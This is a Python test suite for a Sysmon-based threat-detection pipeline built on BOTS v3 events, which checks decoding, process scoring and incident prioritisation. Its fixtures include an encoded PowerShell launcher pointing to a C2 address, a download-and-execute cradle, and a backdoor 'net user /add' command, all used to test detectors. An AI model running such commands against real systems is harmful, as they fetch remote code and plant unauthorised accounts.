"""Sysmon source + process-behavior model, on real BOTS v3 Sysmon events (tests/fixtures)."""
import base64, json, os, sys, unittest
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path[:0] = [ROOT, os.path.join(ROOT, "enrichment"), os.path.join(ROOT, "detection"), os.path.join(ROOT, "intel")]
from tests.test_parsers import load_parsers
from enrich import Context, enrich_record, decode_command
import process_model as M

def sysmon_docs():
    p, ctx, out = load_parsers()["sysmon"], Context(), []
    with open(os.path.join(ROOT, "tests", "fixtures", "bots_samples.ndjson")) as fh:
        lines = fh.readlines()
    for i, line in enumerate(lines):
        row = json.loads(line)
        if "Sysmon" not in row["sourcetype"]:
            continue
        m = p.match(row["_raw"])
        out.append((f"f{i}", enrich_record({"sourcetype": "sysmon", "host": row["host"], "event_time": "2018-08-20T10:00:00Z",
                                             "raw": row["_raw"], **m.groupdict()}, ctx)))
    return out

def proc(name, exe, cmd="", parent="explorer.exe", host="H1", t="2018-08-20T10:00:00Z", extracted=()):
    return {"@timestamp": t, "host": {"name": host}, "user": {"name": "u"},
            "process": {"name": name, "executable": exe, "command_line": cmd, "parent": {"name": parent}},
            "threat": {"extracted": list(extracted)}, "asset": {}}

class SysmonEnrichment(unittest.TestCase):
    def test_real_events_map_to_ecs(self):
        docs = dict(sysmon_docs())
        by_name = {d["process"].get("name", "").lower(): d for d in docs.values() if d["event"]["code"] == "1"}
        net = by_name["net.exe"]
        self.assertEqual(net["user"]["name"], "FyodorMalteskesko"); self.assertEqual(net["user"]["domain"], "AzureAD")
        self.assertEqual(net["process"]["parent"]["name"].lower(), "powershell.exe")
        self.assertIn("/add svcvnc", net["process"]["command_line"])
        self.assertEqual(len(net["process"]["hash"]["sha256"]), 64)
        conn = next(d for d in docs.values() if d["event"]["code"] == "3")
        self.assertEqual(conn["event"]["action"], "network_connection"); self.assertTrue(conn["destination"]["ip"])
        self.assertTrue(all(d["enrichment"]["parsed_ok"] for d in docs.values()))

    def test_decode_encoded_powershell_with_nested_c2(self):
        inner = base64.b64encode("https://45.77.53.176:443".encode("utf-16-le")).decode()
        outer = f"$s=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{inner}'));iex $s"
        cmd = "powershell -noP -sta -w 1 -enc " + base64.b64encode(outer.encode("utf-16-le")).decode()
        text, found = decode_command(cmd)
        self.assertIn("FromBase64String", text)
        self.assertIn({"type": "ip", "value": "45.77.53.176"}, found)
        self.assertEqual(decode_command("powershell -c Get-Date"), (None, []))

    def test_download_cradle_domain_is_extracted(self):
        cmd = "powershell -enc " + base64.b64encode('iex (New-Object Net.WebClient).DownloadString("http://bit.ly/x")'.encode("utf-16-le")).decode()
        self.assertIn({"type": "domain", "value": "bit.ly"}, decode_command(cmd)[1])

class ProcessModel(unittest.TestCase):
    def test_real_attack_events_flagged_benign_not(self):
        docs = sysmon_docs()
        ctx = M.fleet_context(d for _, d in docs)
        res = {d["process"].get("name", "").lower(): M.score(d, ctx) for _, d in docs if d["event"]["code"] == "1"}
        self.assertIn("account_created_cli", res["net.exe"][1]); self.assertGreaterEqual(res["net.exe"][0], M.FLAG)
        self.assertIn("exec_from_user_writable_dir", res["hdoor.exe"][1])
        self.assertLess(res["findstr.exe"][0], M.FLAG)
        self.assertLess(res["netstat.exe"][0], M.FLAG)       # discovery alone (weight 1) never fires

    def test_trusted_dirs_and_masquerading(self):
        self.assertFalse(M.trusted_dir(r"c:\windows\temp\hdoor.exe")); self.assertTrue(M.trusted_dir(r"c:\windows\system32\net.exe"))
        ctx = {"hosts_by_exe": {}}
        self.assertIn("masquerading_name", M.score(proc("iexeplorer.exe", r"C:\windows\temp\unziped\iexeplorer.exe"), ctx)[1])
        self.assertNotIn("masquerading_name", M.score(proc("dasHost.exe", r"C:\Windows\System32\dasHost.exe"), ctx)[1])
        self.assertNotIn("masquerading_name", M.score(proc("ssh.exe", r"C:\Windows\System32\OpenSSH\ssh.exe"), ctx)[1])

    def test_browser_spawning_encoded_powershell(self):
        d = proc("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 "powershell -noP -sta -w 1 -enc SQBmACgAJABQAFMAVgBlAHIA", parent="browser_broker.exe")
        s, hits = M.score(d, {"hosts_by_exe": {}})
        self.assertEqual(set(hits), {"encoded_powershell", "doc_or_browser_spawns_shell"}); self.assertEqual(s, 5)

    def test_alert_levels_and_observables(self):
        weak = proc("DismHost.exe", r"C:\Users\x\AppData\Local\Temp\a\dismhost.exe", parent="cleanmgr.exe", host="A")
        strong = proc("net.exe", r"C:\Windows\System32\net.exe", "net user /add svcvnc pw", parent="powershell.exe", host="B",
                      extracted=[{"type": "ip", "value": "45.77.53.176"}, {"type": "ip", "value": "10.0.0.1"}])
        alerts, _ = M.run([("e1", weak), ("e2", strong)])
        lv = {a["entity"]["host"]: a for a in alerts}
        self.assertEqual(lv["A"]["rule"]["level"], "medium")     # temp folder + rare binary only
        self.assertEqual(lv["B"]["rule"]["level"], "high"); self.assertIn("T1136.001", lv["B"]["rule"]["technique"])
        import lookup
        self.assertEqual(lookup.alert_indicators(lv["B"]), ["45.77.53.176"])   # private 10.0.0.1 never sent

    def test_events_far_apart_make_separate_alerts(self):
        a = proc("net.exe", r"C:\Windows\System32\net.exe", "net user /add x y", t="2018-08-20T10:00:00Z")
        b = proc("net.exe", r"C:\Windows\System32\net.exe", "net user /add z y", t="2018-08-20T12:00:00Z")
        self.assertEqual(len(M.run([("a", a), ("b", b)])[0]), 2)

class KillChainBreadth(unittest.TestCase):
    def test_breadth_raises_priority(self):
        import incidents
        def al(i, tactics, ev):
            return {"alert_id": f"A{i}", "rule": {"name": f"r{i}", "title": "t", "level": "high", "technique": [], "tactic": tactics},
                    "window": {"start": "2018-08-20T10:00:00Z", "end": "2018-08-20T10:05:00Z"}, "entity": {"host": "H"},
                    "max_criticality": 2, "event_count": 1, "evidence": {"event_ids": [ev], "sample": []}}
        narrow = incidents.build_all([al(1, ["execution"], "e1")])[0]
        wide = incidents.build_all([al(1, ["execution", "privilege-escalation"], "e1"),
                                    al(2, ["persistence", "defense-evasion"], "e2")])[0]
        self.assertEqual(narrow["priority"]["score"], 3)
        self.assertEqual(wide["priority"]["score"], 3 + 1 + 2); self.assertEqual(wide["priority"]["label"], "critical")

if __name__ == "__main__":
    unittest.main()
